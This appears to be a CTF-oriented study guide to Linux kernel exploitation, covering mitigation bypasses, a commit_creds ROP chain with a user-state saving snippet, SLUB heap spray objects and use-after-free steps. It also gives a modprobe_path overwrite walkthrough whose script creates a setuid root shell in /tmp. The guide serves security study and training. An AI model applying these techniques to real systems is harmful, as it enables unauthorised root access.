# Linux Kernel Exploitation Master Guide (Kernel Pwn)

Based on the Kernel Exploit Dojo and modern kernel vulnerability research, this guide covers kernel mitigation bypasses, exploitation primitives, and privilege escalation techniques.

## 1. Modern Kernel Mitigations
- **KASLR (Kernel Address Space Layout Randomization)**: Randomizes the base address of the kernel image. Bypassed via kernel pointer leaks (e.g., from uninitialized stack variables, dmesg, `/proc/kallsyms`, or out-of-bounds reads).
- **SMEP (Supervisor Mode Execution Prevention)**: CPU fault if ring 0 attempts to execute user-space code. CR4 bit 20. Bypassed via kernel ROP chains.
- **SMAP (Supervisor Mode Access Prevention)**: CPU fault if ring 0 attempts to read/write user-space data without explicit STAC instruction. CR4 bit 21. Bypassed by performing all ROP and data operations entirely in kernel space.
- **KPTI (Kernel Page Table Isolation)**: Unmaps kernel page tables while running user-mode code to thwart Meltdown. Returning to user space requires calling `swapgs_restore_regs_and_return_to_usermode` or manually restoring CR3 and GS.

## 2. Classic Privilege Escalation: `commit_creds`
When ring 0 control is achieved (e.g. via stack pivot or ROP):
```c
// Objective: commit_creds(prepare_kernel_cred(0))
// 64-bit calling convention: RDI = arg1
```
ROP Sequence:
1. `pop rdi; ret` -> `0`
2. Address of `prepare_kernel_cred`
3. Mov returned `rax` (new cred struct) into `rdi`: `mov rdi, rax; ...; ret` or `pop rdx; ret`
4. Address of `commit_creds`
5. Return to user space (KPTI trampoline):
   ```text
   swapgs_restore_regs_and_return_to_usermode + offset
   dummy rax
   dummy rdx
   user_rip (function launching /bin/sh)
   user_cs
   user_rflags
   user_sp
   user_ss
   ```

Saving user state before triggering kernel exploit:
```c
unsigned long user_cs, user_ss, user_sp, user_rflags;
void save_state() {
    __asm__(".intel_syntax noprefix;"
            "mov user_cs, cs;"
            "mov user_ss, ss;"
            "mov user_sp, rsp;"
            "pushf;"
            "pop user_rflags;"
            ".att_syntax;");
}
```

## 3. The `modprobe_path` Overwrite Technique
`modprobe_path` is a writable kernel global string variable pointing to `/sbin/modprobe` by default. When a user runs a file with an unknown binary format (e.g. invalid ELF magic `\xff\xff\xff\xff`), the kernel executes whatever binary `modprobe_path` points to as **root**.

Exploitation:
1. Overwrite `modprobe_path` in kernel memory with a path you control (e.g., `"/tmp/x"`).
2. Create `/tmp/x` containing:
   ```bash
   #!/bin/sh
   cp /bin/sh /tmp/rootsh
   chmod u+s /tmp/rootsh
   chmod 777 /flag
   ```
3. Create trigger binary `/tmp/dummy` containing bytes `\xff\xff\xff\xff`.
4. Make both executable: `chmod +x /tmp/x /tmp/dummy`.
5. Execute `/tmp/dummy`. The kernel fails to identify format, invokes `/tmp/x` as root!

## 4. Kernel Heap Exploitation (SLUB Allocator)
- **Object Sizes & Caches**: Objects of similar sizes are grouped in caches (`kmalloc-32`, `kmalloc-64`, `kmalloc-128`, ..., `kmalloc-4096`).
- **Spray Objects**:
  - `seq_operations` (32 bytes): allocated via `open("/proc/self/stat", O_RDONLY)`. Leaks single_start function pointer to defeat KASLR.
  - `msg_msg` (arbitrary size): allocated via `msgsnd()`. Useful for arbitrary read and UAF corruption.
  - `tty_struct` (1024 bytes): allocated via `open("/dev/ptmx", O_RDWR)`. Contains function table pointer (`ops`).
- **Use-After-Free (UAF)**:
  1. Trigger free of vulnerable object.
  2. Spray target structures (like `msg_msg` or `tty_struct`) to reclaim the freed slab chunk.
  3. Corrupt target pointers or trigger hijacked function pointer.
